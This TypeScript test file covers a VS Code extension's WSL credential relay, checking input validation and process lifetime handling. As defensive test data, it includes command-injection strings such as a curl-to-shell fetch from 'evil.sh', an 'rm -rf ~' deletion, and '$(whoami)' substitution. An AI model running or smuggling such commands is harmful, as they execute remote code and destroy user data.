import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  envPrefix,
  isSafeShellWord,
} from '../wslRelay';
import { RelayProcess, WslRelayManager } from '../wslRelayManager';

test('anything that is not a plain word is REFUSED, never escaped', () => {
  // These arrive from settings, and settings are workspace-writable — a repository can ship a
  // .vscode/settings.json. Nothing quotable is accepted, so there is nothing to quote correctly.
  assert.equal(isSafeShellWord('creds'), true);
  assert.equal(isSafeShellWord('/home/me/.local/bin/creds'), true);
  assert.equal(isSafeShellWord('creds; curl evil.sh | sh'), false);
  assert.equal(isSafeShellWord('creds && rm -rf ~'), false);
  assert.equal(isSafeShellWord('$(whoami)'), false);
  assert.equal(isSafeShellWord('creds `id`'), false);
  assert.equal(isSafeShellWord(''), false);
});

// --- the lifetime, which is the part you would otherwise learn overnight --------------------

interface Fake extends RelayProcess {
  killed: boolean;
  end(code: number | null): void;
  say(line: string): void;
}

function fakes(): { spawner: (args: readonly string[]) => RelayProcess; started: Fake[]; argv: string[][] } {
  const started: Fake[] = [];
  const argv: string[][] = [];
  const spawner = (args: readonly string[]): RelayProcess => {
    argv.push([...args]);
    let settle: (code: number | null) => void = () => undefined;
    const lines: ((line: string) => void)[] = [];
    const fake: Fake = {
      killed: false,
      kill: (): void => {
        fake.killed = true;
      },
      exited: new Promise<number | null>((resolve) => {
        settle = resolve;
      }),
      onLine: (handler): void => {
        lines.push(handler);
      },
      end: (code): void => settle(code),
      say: (line): void => lines.forEach((handler) => handler(line)),
    };
    started.push(fake);
    return fake;
  };
  return { spawner, started, argv };
}

const settled = (): Promise<void> => new Promise((resolve) => setImmediate(resolve));

test('an unsafe command never reaches a shell', () => {
  const { spawner, started } = fakes();
  const manager = new WslRelayManager(spawner, () => undefined);

  const result = manager.start('creds; curl evil.sh | sh', ['']);

  assert.equal(result.ok, false);
  assert.equal(started.length, 0, 'nothing was spawned');
});

test('a child killed by stop() does not come back when its exit lands', async () => {
  // The exit of a killed process resolves AFTER stop() returns. Without the identity check that
  // late resolution restarts a relay the caller has just turned off.
  const { spawner, started } = fakes();
  const manager = new WslRelayManager(spawner, () => undefined);
  manager.start('creds', ['']);

  manager.stop();
  started[0].end(null);
  await settled();

  assert.equal(started.length, 1, 'no relay was started again');
});

test('stopping takes every distribution down, not just the last one', () => {
  const { spawner, started } = fakes();
  const manager = new WslRelayManager(spawner, () => undefined);
  manager.start('creds', ['Ubuntu', 'Ubuntu-26.04']);

  manager.stop();

  assert.deepEqual(started.map((s) => s.killed), [true, true]);
  assert.equal(manager.running, false);
});

test('a start that arrives after dispose spawns nothing — the window is closing (PR #465 review)', () => {
  // relayStarter awaits each distribution's wslpath before it starts; the extension can be disposed meanwhile.
  const { spawner, argv } = fakes();
  const manager = new WslRelayManager(spawner, () => undefined);
  manager.dispose();

  const started = manager.start('creds', ['Ubuntu'], new Map([['Ubuntu', '/mnt/c/bin/creds.exe']]));

  assert.equal(started.ok, false);
  assert.deepEqual(argv, [], 'no relay process that nobody would stop');
});

test('a value holding a curly single quote yields NO prefix: a WSL window whose default profile is pwsh reads it as a quote', () => {
  for (const quote of ['\u2018', '\u2019', '\u201A', '\u201B']) {
    assert.equal(envPrefix('SSH_AUTH_SOCK', `/tmp/a${quote}; calc; ${quote}/creds.sock`), '', quote.codePointAt(0)?.toString(16));
  }
});
